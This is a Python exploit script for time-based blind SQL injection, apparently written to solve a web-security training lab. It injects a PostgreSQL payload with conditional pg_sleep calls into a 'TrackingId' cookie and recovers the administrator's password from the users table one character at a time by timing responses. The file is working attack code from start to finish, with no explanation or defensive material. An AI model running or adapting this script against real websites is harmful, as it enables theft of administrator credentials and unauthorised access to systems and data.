import sys
import requests
import urllib3
import urllib

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}

def sqli_password(url):
    password_extracted = ""
    for i in range(1, 21):
        for j in range(32, 126):
            sqli_payload = "' || (select case when (username='administrator' and ascii(substring(password, %s, 1))='%s') then pg_sleep(10) else pg_sleep(-1) end from users) --" % (i, j)
            sqli_payload_encoded = urllib.parse.quote(sqli_payload)
            cookie = {'TrackingId' : 'Rp7OQIc9LHgqB2yN' + sqli_payload_encoded, 'session' : 'vbnWNteFgLxOjJLrI441BOvoanJoubie'}
            r = requests.get(url, cookies=cookie, verify=False, proxies=proxies)
            if int(r.elapsed.total_seconds()) > 9:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break
            else:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
                
def main():
    if len(sys.argv) != 2:
        print("(+) Usage: %s <url>" % sys.argv[0])
        print("(+) Example: %s http://example.com/login" % sys.argv[0])

    url = sys.argv[1]
    print("(+) Retrieving administrator password...")
    sqli_password(url)


if __name__ == "__main__":
    main()